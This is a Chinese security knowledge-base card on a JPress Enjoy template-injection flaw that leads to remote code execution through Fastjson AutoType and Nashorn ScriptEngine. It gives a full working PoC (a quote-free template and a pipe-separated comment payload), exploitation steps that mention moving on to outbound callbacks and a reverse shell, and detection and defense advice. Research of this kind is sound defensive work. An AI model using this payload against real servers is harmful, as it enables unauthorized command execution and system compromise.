---
id: web-generic-ssti-jpress-comment-email-enjoy-fastjson-scriptengine-rce
title: JPress 评论邮件通知 Enjoy 模板注入：后台模板设置注入 + 前台评论触发，Fastjson ParserConfig 引 ScriptEngineManager 执行命令
type: scenario
domain: web
path: web/generic/ssti
technique: jpress-enjoy-gettemplatebystring-fastjson-scriptengine-ssti-rce
aliases:
- JPress 模板注入
- JPress SSTI RCE
- ArticleNotifyKit getTemplateByString
- Enjoy 模板 Fastjson 绕引号
- 评论内容管道符传参 SSTI
tags:
- java
- jfinal
- enjoy
- jpress
- ssti
- template-injection
- rce
- fastjson
- scriptengine
- nashorn
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V799
  verified_at: '2026-11-15T04:41:04+08:00'
  notes: 已对照原文与25张图核对：ArticleController#postComment→ArticleNotifyKit.byEmail→doSendEmail 取 article_comment_email_notify_template/_title 交给 Engine.use().getTemplateByString(...).renderToString(paras)（图8-12）、Enjoy 调用栈 Template.renderToString→render→StatList.exec→Set.exec→Assign.eval→Method.eval（图13-15）、无引号管道符模板+评论内容 Class|JSON|js|JS 代码经 Fastjson ParserConfig AutoType 取 Nashorn 执行并弹计算器（图16/19/20）、V5.0.5 cleanXss/escapeHtml 修复（图21-22）均与卡一致。卡片正确指出需后台模板设置写入权限（原文“前台任意输入”表述不严谨），并注明 JDK15+ 无 Nashorn 与 Fastjson safeMode 边界。dedup 复核：与 JFinalCMS Enjoy Beans::instantiate 卡注入点/传参/PoC 不同，新增成立；dup-scan 无涉及本卡 pair。上传 file[] 未打通不建卡合理。未验证点：PoC 未本机执行；原文版本表述矛盾且无受影响区间，未设 affected_versions。
---

## 一句话结论

JPress（原文测试对象为 jpress-4.2.0 源码标签，作者自述实际是 3.0）的评论邮件通知会取后台设置 `article_comment_email_notify_template`/`_title`，直接交给 JFinal Enjoy 的 `Engine.use().getTemplateByString(...).renderToString(paras)` 编译渲染，并把 `article`/`comment`/`user` 作为数据传入；只要能把模板设置写入 `#set` 等 Enjoy 表达式（后台 `/admin/article/setting`），再在前台发一条评论，就能在通知邮件的异步渲染线程里执行任意 Java 方法。模板里出现单引号会解析失败，因此原文改用无引号 payload：把类名、JSON、JS 代码用 `|` 分隔放进 `comment.content`，模板用 `substring/indexOf(124)` 切分，经 Fastjson `ParserConfig` 打开 AutoType 实例化 `ScriptEngineManager`，取 JS 引擎执行 `Runtime.exec`。

## 原理

- **模板来源**：`ArticleNotifyKit#doSendEmail` 中 `emailTemplate = JPressOptions.get("article_comment_email_notify_template")`、`emailTitle = ..._title`，随后 `Engine.use().getTemplateByString(emailTitle).renderToString(paras)` 与 `...getTemplateByString(emailTemplate).renderToString(paras)`。`getTemplateByString` 把字符串当作 Enjoy 模板源码编译，`paras` 里包含 `article`、`comment`、`user` 三个对象。
- **触发路径**：前台 `ArticleController#postComment` 保存评论后调用 `ArticleNotifyKit.notify(article, comment, commentUser)`；开启 `article_comment_email_notify_enable` 时，`byEmail` 把 `doSendEmail` 提交到固定线程池执行，渲染发生在异步线程中（调用栈 `Template.renderToString → Template.render → StatList.exec → Set.exec → Assign.eval → Method.eval`），所以请求本身可能无异常回显，但命令已执行。
- **Enjoy 的执行能力**：Enjoy 支持 `#set(var=expr)`、`#(expr)` 输出、方法调用 `obj.method(...)` 与静态调用 `类名::静态方法(...)`。因此只要模板文本可控，就能调用任意 Java 类方法，属于模板引擎设计能力而非缺陷；危害来自「谁能写这段模板」。
- **为什么模板要写在后台设置里**：`#(comment.content)` 只是把评论内容当字符串输出，不会二次解析；原文最终可用的模板是把 `#set` 表达式写进后台「邮件内容」设置，评论内容只提供数据。原文「前台输入任意内容即可」的表述不严谨，实际需要能修改该模板设置（后台管理员），或存在其它可写模板配置的入口；卡内按「后台模板设置注入 + 前台评论触发」描述。
- **为什么用无引号 payload**：第一版直接在模板里写 `#(e.eval('...exec("calc")'))`，在渲染时抛解析异常（第 3 行单引号非法：`TemplateException ... String template line: 4`）。把字符串全部挪到评论内容，模板只保留不带引号的表达式，即可通过解析。
- **Fastjson 的作用**：Enjoy 不允许 `new`，模板也不能出现引号。`#set(x=com.alibaba.fastjson.parser.ParserConfig::getGlobalInstance())` 拿到全局配置，`x.setAutoTypeSupport(true)` 打开 AutoType，`x.addAccept(类名)` 放行目标类；再用 `com.alibaba.fastjson.JSON::parse(json)` 解析评论内容里提供的 `{"@type":"javax.script.ScriptEngineManager"}`，实例化出 `ScriptEngineManager`，`getEngineByName("js")` 取 Nashorn 引擎，`eval(js代码)` 在 JS 里访问 `java.lang.Runtime` 执行命令。
- **管道符传参**：评论内容形如 `类名|JSON|引擎名|JS代码`；模板用 `str.indexOf(124)`（`|` 的 ASCII 码）和 `substring` 依次切出四段，再配合 `#set` 变量传递，实现整个模板中不出现引号。
- **修复版本的做法**：V5.0.5 在 `XSSHttpServletRequestWrapper#getParameter` 里调用 `cleanXss → StrUtil.escapeHtml`，把请求参数中的 `& < > " '` 转义为 HTML 实体后再交给 `getPara`；评论内容里的引号和尖括号被实体化，Fastjson 的 `{"@type":...}` 与 JS 代码因此失效。

## 触发条件

- 目标为 JPress 且评论邮件通知可用（开启评论功能、开启 `article_comment_email_notify_enable`、配置了管理员邮箱 `web_mater_email`）。
- 攻击者能把恶意 Enjoy 模板写入 `article_comment_email_notify_template`（后台 `/admin/article/setting`，需管理员会话），或存在其它可写该配置/模板的入口；仅有前台评论权限不足以注入模板本身。
- 前台允许发表评论（可未登录或已注册），以便触发 `notify → doSendEmail`。
- classpath 存在 Fastjson，且目标 JDK 有 JS 引擎（JDK 8/11 的 Nashorn；JDK 15+ 默认移除，`getEngineByName("js")` 会失败）。
- 邮件通知在异步线程池执行，命令执行不依赖邮件真正发送成功。

## 利用步骤

1. 以管理员进入 `/admin/article/setting`，开启评论与「评论邮件通知管理员」，填写管理员邮箱。
2. 把「邮件内容」模板替换为无引号 payload（下方 PoC 的模板部分），「邮件标题」可保持普通文本或同样写入 payload。
3. 在前台文章页发表评论，评论内容填 `javax.script.ScriptEngineManager|{"@type":"javax.script.ScriptEngineManager"}|js|java.lang.Runtime.getRuntime().exec("calc")`。
4. 提交后 `postComment → ArticleNotifyKit.notify → byEmail → doSendEmail` 在异步线程执行模板渲染，`#set`/静态调用/Fastjson 依次执行，最终 Nashorn 里调用 `Runtime.exec`。
5. 无回显时把命令换成 DNSlog/HTTP 出网或写文件验证；确认后可换反弹 shell。

## PoC

后台「邮件内容」模板（原文最终可用版本）：

```text
#set(str=comment.content)
#set(x=com.alibaba.fastjson.parser.ParserConfig::getGlobalInstance())
#(x.setAutoTypeSupport(true))
#set(sem=str.substring(0, str.indexOf(124)))
#set(str=str.substring(str.indexOf(124)+1))
#(x.addAccept(sem))
#set(json=str.substring(0, str.indexOf(124)))
#set(str=str.substring(str.indexOf(124)+1))
#set(x=com.alibaba.fastjson.JSON::parse(json))
#set(js=str.substring(0, str.indexOf(124)))
#set(str=str.substring(str.indexOf(124)+1))
#set(e=x.getEngineByName(js))
#(e.eval(str))
```

前台评论内容（`|` 分隔四段，124 为 `|` 的 ASCII 码）：

```text
javax.script.ScriptEngineManager|{"@type":"javax.script.ScriptEngineManager"}|js|java.lang.Runtime.getRuntime().exec("calc")
```

原文截图显示提交评论后计算器弹出；第一版带单引号的 `#(e.eval('...'))` 会在 `renderToString` 抛模板解析异常，不可用。

## 变体与关联

- 变体：若目标 JDK 无 `js` 引擎，可换 `getEngineByExtension`/其它脚本引擎，或改走 `Beans::instantiate`、反射链；Fastjson 也可换成其它可实例化的类。
- 变体：除评论邮件模板外，原文还列出 `/admin/page/setting`、`/admin/product/setting`、`/admin/template/edit`，同类「后台设置/模板内容被当模板编译」的点都可作为注入面。
- 变体：命令执行在异步线程，若需回显可把结果写入评论/文章、写文件或出网；也可直接反弹 shell。
- 关联：[[web-generic-ssti-jfinalcms-enjoy-beans-instantiate-scriptengine-rce]]（同为 Enjoy `#set`+`::` 静态调用取 ScriptEngineManager，但那条是模板文件写入，本条是后台邮件模板设置 + Fastjson 无引号传递）、[[web-generic-ssti-velocity-evaluate-string-template-rce]]（字符串模板编译类 SSTI）、[[web-java-framework-spring-enjoy-template-springmacrocontext-spel-memshell]]（Enjoy 模板取 Spring 上下文的内存马利用）。
- 边界：模板设置写入需要管理员权限（原文未证明存在低权限写入口）；`#(comment.content)` 本身只输出字符串、不会二次解析，不能把 payload 只放进评论；Fastjson AutoType 相关 API 在 1.2.68+ 的 safeMode/autoTypeSupport 默认值下可能需要额外条件。

## 检测与防御

- 检测：监控 `article_comment_email_notify_template`、`article_comment_email_notify_title` 等设置项被写入含 `#set(`、`::`、`ParserConfig`、`ScriptEngineManager`、`substring`、`indexOf(124)` 的内容；后台设置修改后紧跟前台评论提交的访问序列。
- 检测：JVM 中出现 `com.jfinal.template.Template.renderToString` 调用栈下的 `Method.invoke` 反射执行；异步 `article-notify-thread` 线程创建子进程（`calc`、`cmd.exe`、`/bin/sh`）告警。
- 防御：不要把用户/管理员可编辑的配置当作模板源码编译渲染；邮件通知使用固定模板文件，变量只做纯文本替换与 HTML 转义；升级到已修复版本（V5.0.5 起对请求参数做 HTML 转义），或在 `getTemplateByString` 前对模板做静态方法/`#set` 白名单校验。
- 防御：关闭 Enjoy 静态方法表达式（若版本支持 `setStaticMethodExpressionEnabled(false)`）、升级/配置 Fastjson safeMode 关闭 AutoType；模板设置仅限可信管理员并加 CSRF 防护。
